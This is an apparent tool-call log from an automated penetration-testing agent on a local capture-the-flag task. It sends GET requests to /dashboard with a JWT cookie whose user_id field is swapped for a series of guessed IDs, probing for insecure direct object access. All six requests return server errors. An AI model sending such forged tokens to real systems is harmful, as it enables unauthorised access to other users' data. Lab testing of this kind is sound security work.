# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4-1
- **Identifier**: jwt_idor_dashboard_access
- **Call ID**: 3ELbrsfJipSXafBCGsb5bkO6Z0X

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 8192
method: GET
packet: |
    GET /dashboard HTTP/1.1
    Host: 127.0.0.1:32793
    Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjp7e3BhdGh9fSwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahgMQg.md8AzbzUB5ieIL_Stqj2zi9WV_c
    Accept: text/html
paths: |-
    1
    2
    10032
    10033
    0
    admin
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/6] 0 -> Status: 500, Size: 265 bytes
[info] [4/6] 10033 -> Status: 500, Size: 265 bytes
[info] [1/6] 1 -> Status: 500, Size: 265 bytes
[info] [2/6] 2 -> Status: 500, Size: 265 bytes
[info] [3/6] 10032 -> Status: 500, Size: 265 bytes
[info] [6/6] admin -> Status: 500, Size: 265 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3682037063.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #5 ---
Path: 0
Status: 500
Size: 265 bytes
HTTPS: false
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 09:36:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #4 ---
Path: 10033
Status: 500
Size: 265 bytes
HTTPS: false
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 09:36:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #1 ---
Path: 1
Status: 500
Size: 265 bytes
HTTPS: false
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 09:36:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #2 ---
Path: 2
Status: 500
Size: 265 bytes
HTTPS: false
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 09:36:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #3 ---
Path: 10032
Status: 500
Size: 265 bytes
HTTPS: false
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 09:36:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #6 ---
Path: admin
Status: 500
Size: 265 bytes
HTTPS: false
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 09:36:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      0                                                  500      265       
[info] 4      10033                                              500      265       
[info] 1      1                                                  500      265       
[info] 2      2                                                  500      265       
[info] 3      10032                                              500      265       
[info] 6      admin                                              500      265       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
